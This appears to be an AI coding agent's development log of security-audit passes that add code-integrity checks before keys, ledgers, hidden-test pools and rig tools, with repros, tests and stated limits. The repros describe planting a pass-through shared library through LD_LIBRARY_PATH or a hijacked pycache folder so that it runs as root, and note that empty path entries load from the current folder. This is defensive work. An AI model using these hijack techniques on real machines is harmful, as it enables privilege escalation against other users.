- Same repro after the fix: `python -m app.code_files` exits 1 with 7 problems, each folder `nobody` made and the planted cache named `belongs to another user (uid 65534) [Python's bytecode cache folder, ...; pycache-prefix-v1]`. A prefix not made yet under `/tmp`: refused with the "folder of your own" fix. A private `~/.cache/bnh-pycache`, or a `/tmp` folder the owner's Python made first: OK.
- **Broke it on purpose 13 ways, 13 caught**: unwired, `sys.pycache_prefix` ignored, inside not walked, folders above skipped, no folding, missing folder allowed, sticky excusing a missing one, another account's parent allowed, default access lists ignored, nearest existing folder not searched, relative not made absolute, tag missing, a file walked as a folder. (On the old code all 24 tests fail, but only because `cache_prefix=` didn't exist, so the breaks are the real evidence.)
- **Run as `nobody` too** (CI runs as an ordinary account, last session's lesson): 53 passed, 3 root-only skipped.
- Lint (ruff) clean on the changed files.
- **Full suite (one process, umask 022, `ulimit -n 1024`, no .pyc files, like CI): 4,911 passed, 17 skipped, 0 failed (11 m 33 s).** 24 more than 0.5.187's 4,887; the 17 skips are the real-Ubuntu-Mesa tests this machine can't run (CI runs them). The 32 test files that read the docs, re-run after the doc edits: 902 passed, 3 skipped.

**Honest limits.** Like the rest of `code-files-v1`, this runs after Python has started, so a cache that was already planted has already run once; the check stops the worker before it reads keys or takes work, but can't undo that run (close the door, and make new keys if others really had access). Start only; the one-off operator tools don't check. Shared libraries Python's own modules load (`libssl`, `libsqlite3`) found through `LD_LIBRARY_PATH` aren't checked yet: a possible next pass. Like every file rule, this protects you from other accounts, not root or programs running as you. No GPU ran here.

**What you learned**
1. **The code you read isn't always the code that runs.** Python runs a compiled `.pyc` copy whenever its header matches the source's time and size. The `.py` file was never touched; the copy was swapped.
2. **One environment variable can move where code comes from.** `PYTHONPYCACHEPREFIX` is a harmless-looking speed or tidiness setting, but it relocates every compiled file to one folder, and a check that only looks at the usual places misses it.
3. **"Doesn't exist yet" can be the hole.** If you name a folder in a shared place like `/tmp` and someone else creates it first, they own it and decide what's inside. That's why a missing folder is judged by who *could* create it.
4. **Good advice depends on the folder.** For a project folder the fix is `chmod go-w`; for `/tmp` that would break the machine. The new message says "use a folder of your own" instead.
5. **A failing test isn't proof unless it fails for the right reason.** The new tests all failed on the old code, but only because a parameter was missing. Breaking the *new* code 13 different ways, and seeing each break caught, is what shows the tests check the behaviour.

## 2026-12-13 — 0.5.189: Shared libraries follow the code rules (`loaded-libs-v1`, code audit hundred-and-thirteenth pass)

**Why this, this hour.** CI on 0.5.188 (`92952b7`) is green (both test runs, vulns, Netlify checks), PR #5 has no conflicts (it waits for your review) and `main` hasn't moved. Every unchecked task still needs the rig or a decision from you, so this is another audit pass, starting from the limit 0.5.188 wrote down: "shared libraries Python's own modules load (`libssl`, `libsqlite3`) found through `LD_LIBRARY_PATH` aren't checked yet."

**Shown first (0.5.188)**, on this cloud machine with the real `nobody` account and Ubuntu's `/usr/bin/python3.13` (its `_sqlite3` and `_ssl` load the system's `libsqlite3.so.0` and `libssl.so.3`). The owner sets `LD_LIBRARY_PATH=/tmp/bnh-ldlib-repro`; `nobody` makes that folder first and puts in its own `libsqlite3.so.0`, built with gcc: one line runs when it loads, and every sqlite call is handed on to the real library, so nothing looks wrong:

```
drwxr-xr-x nobody nogroup /tmp/bnh-ldlib-repro
-rwxr-xr-x nobody nogroup /tmp/bnh-ldlib-repro/libsqlite3.so.0
LD_LIBRARY_PATH: /tmp/bnh-ldlib-repro
code_files.problems(): []
proof file: planted libsqlite3 ran as uid 0
```

Then, testing how the real loader reads the variable (a planted library in the current folder): `""` loaded nothing; `":"`, `"/nonexistent:"` and `"/nonexistent;"` all **loaded it from the current folder**; `"/nonexistent"` didn't; `"$ORIGIN/..."` was expanded and loaded it.

**What shipped**
- `app/code_files.py`: rule 7, `loaded-libs-v1`. (a) Every file this process has mapped as code, read from `/proc/self/maps` (`mapped_code()`), follows `run-files-v1`: yours or root's, nobody else can change it or swap it in the folders above. That covers `LD_PRELOAD` and libraries from anywhere; files the earlier rules already checked aren't listed twice, and deleted or memory-only mappings are skipped. (b) Every folder `LD_LIBRARY_PATH` names, and every folder inside it (glibc looks in `glibc-hwcaps/...` too), follows the code-folder rules (sticky no excuse); folders above follow rule 3; a missing folder must not be creatable by others. Empty entries are checked as the current folder, `;` splits like `:`, `$` entries are refused, and both the value the loader read at start (`/proc/self/environ`) and the current one are checked. `problems()` takes `mapped=` and `library_paths=` (default: this process).
- `tests/test_loaded_libs.py` (new, 44 tests; 2 root-only ones build a real library with gcc and have the real `nobody` account plant it, through `LD_LIBRARY_PATH` and through `LD_PRELOAD`).
- Existing unit tests that check one rule on its own now pass `mapped=[], library_paths=[]`, so the machine they run on can't add problems; `tests/test_settings_names.py` lists `LD_LIBRARY_PATH` as read-to-check, not a setting (the full run caught that one).
- Docs: prototype README section (the 0.5.188 limit now points to it), TASKS (and the audit list), ROADMAP, changelog; version 0.5.189.

**Proof**
- Same repro after the fix: `problems()` names the folder and the planted library, each as `belongs to another user (uid 65534) [... LD_LIBRARY_PATH ...; loaded-libs-v1]`. With `LD_PRELOAD` instead: the mapped-file check names it. With `LD_LIBRARY_PATH` set and sqlite not imported yet: the folder check still finds both. A clean start here: no problems, about 0.3 s.
- **Broke it on purpose 16 ways, 16 caught**: map check unwired; library path unwired; empty entries skipped; `;` not a separator; `$` allowed; missing folder allowed; sticky excusing a missing one; inside not walked; start-up value not read; current value not read; deleted files kept; data mappings counted as code; already-checked files listed again; the program listed again; folders above skipped; tag missing.
- **Run as `nobody` too** (CI runs as an ordinary account): the new tests pass, the 2 root-only ones skip. (Six `test_acl.py` tests fail as `nobody` here with or without this change, because of how this machine's second account is set up; they pass as root and on CI.)
- Lint (ruff) clean on `app/code_files.py` and the new test file.
- **Full suite (one process, umask 022, `ulimit -n 1024`, no .pyc files, like CI): 4,955 passed, 17 skipped, 0 failed (14 m 21 s).** 44 more than 0.5.188's 4,911; the 17 skips are the real-Ubuntu-Mesa tests this machine can't run (CI runs them). The first full run had 1 failure (the settings-name list, fixed above); this is the run after the fix.

**Honest limits.** Like the rest of `code-files-v1`, this runs after Python has started, so a library already planted has already run once; the check stops the worker before it reads keys or takes work, but can't undo that run (close the door, and make new keys if others really had access). Library folders written inside other libraries (`RUNPATH`) are only checked once something is loaded from them, not ahead of time. A library replaced after loading (`(deleted)`) can't be looked at. Start only; the one-off operator tools don't check. Like every file rule, this protects you from other accounts, not root or programs running as you. No GPU ran here.

**What you learned**
1. **The code that runs includes code you never import by name.** `import sqlite3` looks like pure Python, but it pulls in a C library the system finds by searching folders, and `LD_LIBRARY_PATH` puts your folders at the front of that search.
2. **A swapped library can be invisible.** The planted file passed every call on to the real one, so the program worked perfectly; the only sign was one extra line of code that ran as you.
3. **An empty entry is not nothing.** `LD_LIBRARY_PATH="/opt/lib:"` (a trailing colon, easy to get from a script that does `$OLD:/opt/lib` when `$OLD` is empty) means "also look in whatever folder I happen to be started from". The real loader did exactly that here.
4. **Ask the running program, not the setting.** `/proc/self/maps` lists every file actually loaded as code, wherever it came from, so one check covers `LD_PRELOAD`, `LD_LIBRARY_PATH` and anything else, instead of guessing from settings.
5. **The loader reads its settings once, at start.** Changing `os.environ` later doesn't change where it looks, so the check reads the start-up value from `/proc/self/environ` as well as the current one.
6. **A full test run catches what a focused one can't.** A separate test makes sure every environment name the code reads is known; only the full suite ran it, and it rightly asked what `LD_LIBRARY_PATH` is.

## 2026-12-13 — 0.5.190: The code check comes before every key (`code-before-keys-v1`, code audit hundred-and-fourteenth pass)

**Why this, this hour.** CI on 0.5.189 (`295ea0c`) is green (both test runs, vulns, Netlify checks), PR #5 has no conflicts (it waits for your review) and `main` hasn't moved. Every unchecked task still needs the rig or a decision from you, so this is another audit pass. This time it closes a limit `code-files-v1` has written down since 0.5.138 ("only the worker and coordinator check; the one-off operator tools don't"), and while checking it, a gap in the coordinator its docs didn't mention.

**Shown first (0.5.189)**, on a copy of the prototype in `/srv/bnh-repro` with `app/__pycache__` left open to other accounts (mode 777):

```
$ python -m app.code_files
1 problem(s) (code-files-v1):
  - other users can add files to /srv/bnh-repro/prototype/app/__pycache__, ...
$ python -m app.signing --key-file /srv/bnh-repro/keys/coord.key
public_key  abb42adb6de29fd548ce69653e99914db32227335a2d3a2e7358a3ab9271d3d8
fingerprint ddc7-40a7-6598-2b11
$ ls /srv/bnh-repro/keys
coord.key
```

The coordinator: `create_app()` returned with a **new signing key made and loaded** (`signing key file made and loaded: True`), and only when serving began did it say `coordinator not started` (`CodeFilesError`). The docs said the check "stops before it reads keys"; for the coordinator that wasn't so. `key_rotation`, `release keygen`/`sign`, `rewards report --sign` and the tools that send the operator token (`challenge_pool`, `submit send`, `rehearsal --url`) never checked at all.

**What shipped**
- `app/signing.py`: `check_code_before_key()` runs the code check and turns a problem into the `SigningKeyError` every tool already prints. `ManifestSigner.load_or_create` (and so `load`) calls it before looking at the file.
- `app/key_rotation.py`: `make-handover-key` makes its key without `load_or_create`, so it calls the check itself.
- `app/main.py`: `create_app()` checks (with the coordinator's own message and log line) before loading or making the key. The start-of-serving check stays.
- `app/operator_client.py`: `check_operator_url()`, which every token-sending tool calls before connecting, checks first.
- `app/release.py`: `keygen` turns the error into a `ReleaseError` instead of a traceback.
- `app/code_files.py`: `enforce()` takes `stopped_before=`, so messages say what was held back ("so it stopped before opening the signing key coord.key").
- `tests/test_code_before_keys.py` (new, 21 tests); `tests/test_code_files.py`: the coordinator test now expects the stop in `create_app()`, plus one test that keeps the start-of-serving check covered.
- Docs: prototype README section (older limit notes point to it), TASKS (and the audit list), ROADMAP, changelog; version 0.5.190.

**Proof**
- Same repro after the fix: `python -m app.signing` printed `error: other users on this machine can change code the program runs (code-files-v1), so it stopped before opening the signing key coord.key; ...` with the `chmod go-w` fix, and made no key. `create_app()` refused before the key (`key file made: False`). After the printed `chmod go-w`, the same command made the key.
- **18 of the 21 new tests fail on 0.5.189's code**, for the right reason (key made or read, tokens' URL accepted); the 3 that pass are the "door shut, everything still works" ones.
- **Broke it on purpose 7 ways, 7 caught**: key loader unwired; checked only for new keys (an existing one still read); handover key unwired; coordinator unwired; operator tools unwired; `release keygen` not catching it; the "stopped before" words dropped.
- **Run as `nobody` too** (CI runs as an ordinary account): 52 passed, 2 root-only skipped.
- No new lint findings in the changed files (ruff; the older import-order notes in `main.py`, `release.py`, `operator_client.py` and `key_rotation.py` were already there and are unchanged in count).
- **Full suite (one process, umask 022, `ulimit -n 1024`, no .pyc files, like CI): 4,976 passed, 17 skipped, 1 failed (14 m 42 s).** The one failure, `test_pycache_prefix.py::test_a_cache_really_planted_by_nobody_runs_and_is_found`, fails the same way on 0.5.189's code: this session's venv was under `/root`, which `nobody` can't enter (`Permission denied: '/root/bnh-venv/bin/python'`). With a venv in `/opt` it passes (78 passed across that file, the new file and `test_code_files.py`). The 32 test files that read the docs, re-run after the doc edits: 902 passed, 3 skipped.

**Honest limits.** Code that was already planted has run once before any check, and it runs as you, so it could have read the key file itself. This doesn't undo that; it stops our programs from *using* a key or the operator token while the door is open, and tells you, so you know to close it and make new keys. Operator tools that open neither a private key nor the token (`ledger_copy`, `release verify`, `backup`, the checkers) still don't check. Like every file rule, this protects you from other accounts, not root or programs running as you. No GPU ran here.

**What you learned**
1. **"Before" depends on where you put the check.** The coordinator did check, but in the step that starts serving, and the step before it had already opened the key. Putting a guard in the right *order* matters as much as having it.
2. **Guard the door everyone walks through.** Instead of adding a check to eight tools one by one (and forgetting the ninth), it now sits in the one function every key goes through, plus the one URL check every token-sending tool already calls.
3. **Look for the side door.** One tool (`make-handover-key`) made its key without going through that function, so it needed its own check; a test that breaks the wiring proved it.
4. **A test that fails for the wrong reason isn't proof.** The full run had one failure; it failed the same way on the old code, because of where this session put Python, not because of the change. Running it again from a folder the second account can reach showed that.
5. **Error messages should say what didn't happen.** "So it stopped before opening the signing key coord.key" tells you the key wasn't touched by *this* tool, which is what you need to decide whether to make new keys.

## 2026-12-13 — 0.5.191: The code check comes before the ledger (`code-before-ledger-v1`, code audit hundred-and-fifteenth pass)

**Why this, this hour.** CI on 0.5.190 (`885b7a4`) is green (both test runs, vulns, Netlify checks), PR #5 has no conflicts (it waits for your review) and `main` hasn't moved. Every unchecked task still needs the rig or a decision from you, so this is another audit pass. It closes the limit 0.5.190 wrote down: "operator tools that open neither a private key nor the token (`ledger_copy`, `backup`, ...) still don't check". Those tools open the ledger, which holds every hidden test's answer and the enrollment codes, and one of them writes the copy that gets published.

**Shown first (0.5.190)**, on a copy of the prototype in `/srv/bnh-repro` with `app/__pycache__` left open to other accounts (mode 777). `python -m app.code_files` named the problem, and then every ledger tool went ahead, exit 0, not a word:

```
$ python -m app.code_files
1 problem(s) (code-files-v1):
  - other users can add files to /srv/bnh-repro/prototype/app/__pycache__, ...
$ python -m app.workers --db data/ledger.sqlite3 enroll --owner alice
bnhe_<a new one-time code>                     # printed in full
$ python -m app.backup make ...                # full backup written
$ python -m app.incident ... pause --reason test   # PAUSED
$ python -m app.review ...                     # held results read
$ python -m app.ledger_copy export ... --out data/copy.sqlite3   # the copy meant for publishing
```

**What shipped**
- `app/code_files.py`: `before_ledger()` (the check, "so it stopped before opening the ledger <name>") and `ledger_refusal()` (the same as one printable error for command-line tools).
- `app/ledger.py`: `Ledger()` calls it first for every ledger that isn't a stranger's copy, before any byte is read (no file, lock or side file made). This is the backstop: a tool nobody wired up still can't open one. `check_code=False` only for the private, empty reference ledger `copy_guard` builds to compare copies against.
- First-thing checks with one plain `error: ...` and exit 2 in `workers` (all commands), `backup make|check|restore`, `incident`, `review`, `vouches`, `ledger_copy export`, `rewards report` (live ledger or backup, not a copy), `practice_ledger`, and `rehearsal --local` (`Refusing: ...`).
- Strangers' copies are not checked on purpose (`ledger_copy info|compare`, `rewards report|verify` on a copy, `publish_report check`): anyone may check a copy with any clone, and a copy holds nothing secret.
- `app/rehearsal.py`: found by the first full test run. The local rehearsal turned the `bnh` log level down *before* making its ledger and only put it back if a later step failed; refused at the ledger, it left the level down, and three later tests in the same process saw no log lines. It now changes the level only once the ledger is made.
- `tests/test_code_before_ledger.py` (new, 32 tests). Docs: prototype README section (the 0.5.190 limit points to it), `code_files` notes, TASKS (and the audit list), ROADMAP, changelog; version 0.5.191.

**Proof**
- Same repro after the fix: all of the above plus `backup check`, `backup restore`, `vouches`, `rewards report`, `practice_ledger make` and `rehearsal --local` printed the problem with its `chmod go-w` fix and exit 2; every file in `data/` kept its size and time. A report from the shared copy still worked. After the printed `chmod go-w`, `review` and `ledger_copy export` worked again.
- **28 of the 32 new tests fail on 0.5.190's code**, for the right reason (ledger opened, code printed, files written). The 4 that pass are the "a stranger's copy still works" ones and the list-length check.
- **Broke it on purpose 17 ways, 17 caught**: the `Ledger()` backstop removed; `check_code` ignored; strangers' copies checked too; each of `workers`, `backup`, `incident`, `review`, `vouches`, `ledger_copy export`, `practice_ledger` unwired; `rewards` checking copies too, or not catching the error; `rehearsal` not catching it; the printable refusal saying nothing; the "stopped before" words dropped; a refusal remembered as a pass; the rehearsal's log level turned down before its ledger again. (The "remembered as a pass" break was missed by the first version of the tests; a new test now opens the ledger three times with the door open.)
- **Run as `nobody` too** (CI runs as an ordinary account): this file and 0.5.190's, 53 passed.
- Lint (ruff): no new findings in the changed files (the older import-order notes in other files are unchanged in count).
- **Full suite (one process, umask 022, `ulimit -n 1024`, no .pyc files, like CI): 5,009 passed, 17 skipped, 0 failed (11 m 22 s).** 32 more than 0.5.190's 4,977; the 17 skips are the real-Ubuntu-Mesa tests this machine can't run (CI runs them). The first full run had 3 failures (the rehearsal's log level, fixed above); this is the run after the fix.

**Honest limits.** Code that was already planted has run once before any check, and it runs as you, so it could have read the ledger itself. This stops *our* tools from making codes, backups and the published copy while the door is open, and tells you, so you know to close it (and, if others really had access, treat the hidden tests and codes as seen: issue new tests, revoke unused codes). `rewards report` reads a file's copy header (through the hardened stranger's-copy path) before it knows whether the file is your live ledger. `ledger_format check`, `release verify` and the site checkers still don't check (they read nothing secret). Like every file rule, this protects you from other accounts, not root or programs running as you. No GPU ran here.

**What you learned**
1. **Secrets aren't only keys.** The ledger file is as sensitive as the signing key: it holds every hidden test's right answer. Anything that guards "before the key" should also guard "before the ledger".
2. **One backstop plus clear front doors.** Putting the check inside `Ledger()` means a tool someone adds next year is covered automatically (it fails loudly). Checking again at the top of each tool turns that loud failure into one readable sentence instead of a wall of Python error text.
3. **Know who the check is for.** Your own ledger needs it; a stranger's published copy doesn't, because checking someone else's copy is exactly what any member of the public should be able to do with any download.
4. **Tests can lie by being too kind.** The first tests only ever checked "refused once". A deliberate break that remembered a refusal as a pass slipped through, so a new test asks three times in a row.
5. **The full run finds what the focused run can't.** The new file passed on its own; only the whole suite showed that an early exit in the rehearsal left a setting changed for every later test. Changing the *order* of two lines fixed it.

## 2026-12-13 — 0.5.192: The code check comes before the hidden-test pool (`code-before-pool-v1`, code audit hundred-and-sixteenth pass)

**Why this, this hour.** CI on 0.5.191 (`b553f91`) is green (both test runs, vulns, Netlify checks), PR #5 has no conflicts (it waits for your review) and `main` hasn't moved. Every unchecked task still needs the rig or a decision from you, so this is another audit pass. 0.5.190 put the code check before keys and the operator token, 0.5.191 before the ledger. The third place hidden-test answers live is the private pool file (`python -m app.challenge_pool`), and only its three network commands checked.

**Shown first (0.5.191)**, on a copy of the prototype in `/srv/bnh-repro` with `app/__pycache__` left open to other accounts (mode 777), pool in a private folder:

```
$ python -m app.code_files
1 problem(s) (code-files-v1):
  - other users can add files to /srv/bnh-repro/prototype/app/__pycache__, ...
$ python -m app.challenge_pool init --pool /srv/bnh-pool/pool.json                # Created ..., exit 0
$ python -m app.challenge_pool make-demo --pool /srv/bnh-pool/pool.json --count 3 # Added 3, exit 0
$ python -m app.challenge_pool add --pool /srv/bnh-pool/pool.json --file /srv/bnh-pool/answers.jsonl  # Added 1, exit 0
$ python -m app.challenge_pool stamp-model --pool /srv/bnh-pool/pool.json         # exit 0
$ python -m app.challenge_pool status --pool /srv/bnh-pool/pool.json              # 4 ready, exit 0
$ OPERATOR_TOKEN=x python -m app.challenge_pool issue ...                         # Refusing (already covered)
```

**What shipped**
- `app/code_files.py`: `before_pool()` ("so it stopped before opening the hidden-test pool <name>") and `pool_refusal()` (one printable `Refusing: ...` plus the problems); rule name `code-before-pool-v1`.
- `app/challenge_pool.py`: every command checks first, before the pool, its lock file or an answers file is touched and before `make-demo` computes answers (exit 2, nothing on standard output). Backstop in `load_pool`, `save_pool`, `init_pool` and `locked_pool`, so a script calling the library directly is refused before any byte is read or lock file made.
- `tests/test_code_before_pool.py` (new, 26 tests). Docs: prototype README section, TASKS (and the audit list), ROADMAP, changelog; version 0.5.192.

**Proof**
- Same repro after the fix: `init`, `make-demo`, `add`, `stamp-model` and `status` each printed the problem with its `chmod go-w` fix, exit 2, nothing on standard output; the pool folder's files were unchanged byte for byte (no new pool, no lock file). After the printed `chmod go-w`, `status` worked again (4 ready).
- **21 of the 26 new tests fail on 0.5.191's code**, for the right reason (pool read or written, answers file read, practice answers computed). The 5 that pass: the three "coordinator never contacted" cases (the operator URL check already covered those), the command-list check and the message-format check.
- **Broke it on purpose 14 ways, 14 caught**: the command-line check removed, or skipped; each of the four backstops removed (`load_pool`, `save_pool`, `init_pool`, `locked_pool`); the refusal printed to standard output; exit 1 instead of 2; `pool_refusal` swallowing the error; the "stopped before" words dropped; the file name dropped; the check doing nothing; a refusal remembered as a pass; the once-per-process rule dropped.
- **Run as `nobody` too** (CI runs as an ordinary account): the new file, the pool and pool-lock tests and 0.5.191's file, 114 passed.
- Lint (ruff): no findings in the three changed files.
- **Full suite (one process, umask 022, `ulimit -n 1024`, no .pyc files, like CI): 5,035 passed, 17 skipped, 0 failed (11 m 21 s).** 26 more than 0.5.191's 5,009; the 17 skips are the real-Ubuntu-Mesa tests this machine can't run (CI runs them).

**Honest limits.** Code that was already planted has run once before any check, and it runs as you, so it could have read the pool itself. This stops *our* tool from reading, adding to or making answers while the door is open, and tells you, so you know to close it (and, if others really had access, treat the unsent tests as seen: retire them and make new ones). `model_registry` (which model file is pinned) and `meme_gallery` still don't check; neither holds a secret, but the pin decides which model file jobs are checked against, so it's the natural next one. Guards against other accounts, not root or anything running as you. No GPU ran here.

**What you learned**
1. **Find every copy of the secret.** The hidden-test answers live in three places: the ledger, the pool file, and any answers file you hand to `add`. Guarding two of three still leaves a door.
2. **"It refused once" isn't the same as "it's covered".** `issue` already refused, which made the pool look protected; the quiet commands (`status`, `add`) were the gap. Testing every command, not just the scary one, is what found it.
3. **Check before you *make* a secret, not only before you read one.** `make-demo` computes answers with the program's own code, so planted code could choose the "right" answers. The check now runs before that computation.
4. **Backstops catch the scripts you didn't write.** The command line gives a nice message; the check inside `load_pool`/`save_pool` catches anyone who imports the library and calls it directly.

## 2026-12-13 — 0.5.193: The code check comes before the model pin (`code-before-registry-v1`, code audit hundred-and-seventeenth pass)

**Why this, this hour.** CI on 0.5.192 (`a4a6fd9`) is green (both test runs, vulns, Netlify checks), PR #5 has no conflicts (it waits for your review) and `main` hasn't moved. Every unchecked task still needs the rig or a decision from you, so this is another audit pass, the one 0.5.192 named as next: `model_registry`. Its pin is the sha256 every AI job's model file is checked against, and `pin`, `verify` and `download` compute or vouch for that hash with this code, without the code check.

**Shown first (0.5.192)**, on a copy of the prototype with `app/__pycache__` left open to other accounts (mode 777), registry in a private folder:

```
$ python -m app.code_files
1 problem(s) (code-files-v1):
  - other users can add files to <repro>/prototype/app/__pycache__, ...
$ python -m app.model_registry pin tiny-test-model <repro>/m/tiny.gguf --no-expected-hash
pinned tiny-test-model: sha256=cfcf9be1... size=9          # exit 0, registry rewritten
$ python -m app.model_registry verify tiny-test-model <repro>/m/tiny.gguf
ok                                                          # exit 0
$ python -m app.model_registry download tiny-test-model <repro>/m2 --yes-download
download refused: download failed (ProxyError)              # folder made, network tried
```

**What shipped**
- `app/code_files.py`: `before_registry(doing)` and `registry_refusal(doing)` (one printable `Refusing: ...` plus the problems); rule name `code-before-registry-v1`.
- `app/model_registry.py`: `pin`, `verify` and `download` check first, before the registry, its lock file, the model file or the network (exit 2, nothing on standard output); each message says what was not done ("pinning a model in registry.json", "checking tiny.gguf against the pin", "downloading a model into m2"), file names made safe to print. Backstop in the library's `pin()` and `download()`. `list` is not checked (it decides nothing); `verify_file()` isn't checked again (the worker already refuses to start with the door open).
- `tests/test_code_before_registry.py` (new, 20 tests). Docs: prototype README section (and a note on 0.5.192's limit), module notes, TASKS (and the audit list), ROADMAP, changelog; version 0.5.193.

**Proof**
- Same repro after the fix: `pin`, `verify` and `download` each printed the problem with its `chmod go-w` fix and exit 2; the registry was unchanged byte for byte and no `m2` folder was made. `list` still worked. After the printed `chmod go-w`, `pin` worked again.
- **17 of the 20 new tests fail on 0.5.192's code**, for the right reason (pin written, file hashed, "ok" printed, folder made). The 3 that pass: `list` still works, the command-list check and the message-format check.
- **Broke it on purpose 14 ways, 14 caught**: each library backstop removed (`pin()`, `download()`); the command-line check removed; `verify` or `download` left out of it; the refusal on standard output; exit 1 instead of 2; `registry_refusal` swallowing the error; the "stopped before" words dropped; the registry file name dropped; the file name printed raw; the check doing nothing; a refusal remembered as a pass; the once-per-process rule dropped.
- **Run as `nobody` too** (CI runs as an ordinary account): the new file, model-fetch, registry-lock and 0.5.192's pool file, 165 passed.
- Lint (ruff): no new findings (the 4 older ones in `model_registry.py` are unchanged).
- **Full suite (one process, umask 022, `ulimit -n 1024`, no .pyc files, like CI): 5,055 passed, 17 skipped, 0 failed (16 m 53 s).** 20 more than 0.5.192's 5,035; the 17 skips are the real-Ubuntu-Mesa tests this machine can't run (CI runs them).

**Honest limits.** Code already planted has run once before any check, and it runs as you. This stops our tools from writing or vouching for a pin while the door is open, and tells you; if others really had access, re-check the model file against the sha256 on the model's page and pin again. `python -m app.repeat_check` (runs the pinned model on the rig to measure repeatability) relies on `verify_file` and doesn't check up front yet, which is the natural next pass; `meme_gallery` doesn't check (it holds nothing secret). Guards against other accounts, not root or anything running as you. No GPU ran here and nothing was downloaded.

**What you learned**
1. **A "public" file can still be a trust anchor.** The registry isn't secret (it's in the repo), but the pin inside it decides which model file every job is checked against. Protect what *decides* trust, not only what's secret.
2. **Read-only isn't the same as harmless.** `verify` changes nothing, but it answers a question you act on ("is this the right file?"). A lying answer is as bad as a bad write. `list`, which only shows the file, decides nothing, so it's left alone.
3. **Say what you didn't do.** "Stopped before pinning a model in registry.json" tells you exactly which step was skipped, so you know nothing changed and what to re-run after the fix.
4. **Don't pay twice for one check.** The worker already checks at start-up and the result is remembered for that process, so the per-job `verify_file()` doesn't need its own check; the command-line tools, which never started a worker, do.

## 2026-12-13 — 0.5.194: The code check comes before the repeat check (`code-before-repeat-v1`, code audit hundred-and-eighteenth pass)

**Why this, this hour.** CI on 0.5.193 (`de049e3`) is green (both test runs, vulns, Netlify checks), PR #5 has no conflicts (it waits for your review) and `main` hasn't moved. Every unchecked task still needs the rig or a decision from you, so this is another audit pass, the one 0.5.193 named as next: `repeat_check`. It's the tool you'll run on both RX 470s to decide the tolerance rule (when two rigs' answers count as "the same"), and neither of its commands ran the code check.

**Shown first (0.5.193)**, on a copy of the prototype with `app/__pycache__` left open to other accounts (mode 777), a tiny pinned file and a fake llama-cli:

```
$ python -m app.code_files
1 problem(s) (code-files-v1):
  - other users can add files to <repro>/prototype/app/__pycache__, ...
$ python -m app.repeat_check collect --payload job.json --runs 2 --label card0 --out-dir <repro>/out0
2 of 2 runs answered; saved in <repro>/out0                 # exit 0: model hashed, job run, answers saved
$ python -m app.repeat_check compare <repro>/out0
Current rule holds.                                         # exit 0
```

**What shipped**
- `app/code_files.py`: `before_repeat(doing)` and `repeat_refusal(doing)` (one printable `Refusing: ...` plus the problems); rule name `code-before-repeat-v1`.
- `app/repeat_check.py`: `collect` and `compare` check first, before the payload, the output folder, the card lock, the model file or any answer (exit 2, nothing on standard output); each message says what was not done ("running the AI job and saving its answers in out1", "comparing the answers in 2 folders"), folder names made safe to print. Backstop in the library's `collect()`, `load_folder()` and `compare()`.
- `tests/test_code_before_repeat.py` (new, 19 tests). Docs: prototype README section (and a note on 0.5.193's limit), module notes, TASKS (and the audit list), ROADMAP, USER_TODO (one line: what to do if the repeat check says `Refusing`), changelog; version 0.5.194.

**Proof**
- Same repro after the fix: `collect` and `compare` each printed the problem with its `chmod go-w` fix and exit 2; no `out1` folder was made and every file outside the code was unchanged. After the printed `chmod go-w`, `compare` said "Current rule holds." again.
- **16 of the 19 new tests fail on 0.5.193's code**, for the right reason (answers saved, fake llama-cli run, files read, a verdict given). The 3 that pass: the command-list check, `--help` still working, and the message format.
- **Broke it on purpose 14 ways, 14 caught**: the command-line check removed; `compare` or `collect` left out of it; each library backstop removed (`collect()`, `load_folder()`, `compare()`); the refusal on standard output; exit 1 instead of 2; `repeat_refusal` swallowing the error; the "stopped before" words dropped; the folder name dropped; the name printed raw; the check doing nothing; "folders" always plural.
- Lint (ruff): no findings in the three changed files.
- **Run as `nobody` too** (CI runs as an ordinary account): the new file, `test_repeat_check`, `test_code_before_registry`, `test_card_lock` and `test_pycache_prefix`, 148 passed, 1 skipped.
- **Full suite (one process, umask 022, `ulimit -n 1024`, no .pyc files, like CI): 5,073 passed, 17 skipped, 1 failed (16 m 50 s).** The one failure was this machine, not the code: `test_pycache_prefix`'s real-`nobody` test couldn't start Python because I'd put the venv in a private folder (`Permission denied`); with the venv somewhere `nobody` can read, it passes. That's 19 more tests than 0.5.193's 5,055 + 17 skipped; the 17 skips are the real-Ubuntu-Mesa tests this machine can't run (CI runs them).

**Honest limits.** Code already planted has run once before any check, and it runs as you. This stops our tool from making or judging repeat-check evidence while the door is open, and tells you; if others really had access, throw away the folders made while it was open and collect again. The Phase 3 rig tools (`gpu_run`, `phase3_check`, `hw_inventory`, `gpu_sensors`) still don't check up front; their reports are the evidence that a card really did the work, so they're the natural next pass. Guards against other accounts, not root or anything running as you. No GPU ran here.

**What you learned**
1. **Evidence is only as good as the tool that made it.** The repeat check doesn't hold a secret, but you'll set a rule from what it prints. If someone could change the tool, they could change the rule you pick.
2. **Check before the expensive part.** On the rig, `collect` can run for many minutes per card. Refusing *before* locking the card and loading the model saves that time and leaves nothing half-made to clean up.
3. **"Files only" doesn't mean "harmless".** `compare` never touches the GPU, but its yes/no is the decision. Same lesson as `verify` last hour: guard what decides, not only what writes.
4. **Count what the old code gets wrong.** 16 of 19 new tests fail on the old code. That's the proof the tests test the fix, not just that the new code runs.

## 2026-12-13 — 0.5.195: The code check comes before the rig tools (`code-before-rig-v1`, code audit hundred-and-nineteenth pass)

**Why this, this hour.** CI on 0.5.194 (`c190707`) is green (both test runs, vulns, Netlify checks), PR #5 has no conflicts (it waits for your review) and `main` hasn't moved. Every unchecked task still needs the rig or a decision from you, so this is another audit pass, the one 0.5.194 named as next: the four Phase 3 rig tools. Their reports are how you'll show a card really did the work, and none of them ran the code check.

**Shown first (0.5.194)**, on a copy of the prototype with `app/__pycache__` left open to other accounts (mode 777). No GPU here, so the cards were missing, but every file was written:

```
$ python -m app.code_files
1 problem(s) (code-files-v1):
  - other users can add files to <repro>/prototype/app/__pycache__, ...
$ python -m app.hw_inventory --out inv.json                          # exit 0, saved
$ python -m app.gpu_sensors --out sens.json                          # exit 0, saved
$ python -m app.gpu_run --card card0 --out run0.json -- /bin/echo hi # exit 0, command ran, saved
$ python -m app.phase3_check --inventory inv.json run0.json --out p3.json
[x] Record Ubuntu release: Ubuntu 24.04.5 LTS
[x] Record kernel: kernel 6.18.44-fc-v1607                           # items ticked, saved
```

**What shipped**
- `app/code_files.py`: `before_rig(doing)` and `rig_refusal(doing)` (one printable `Refusing: ...` plus the problems); rule name `code-before-rig-v1`.
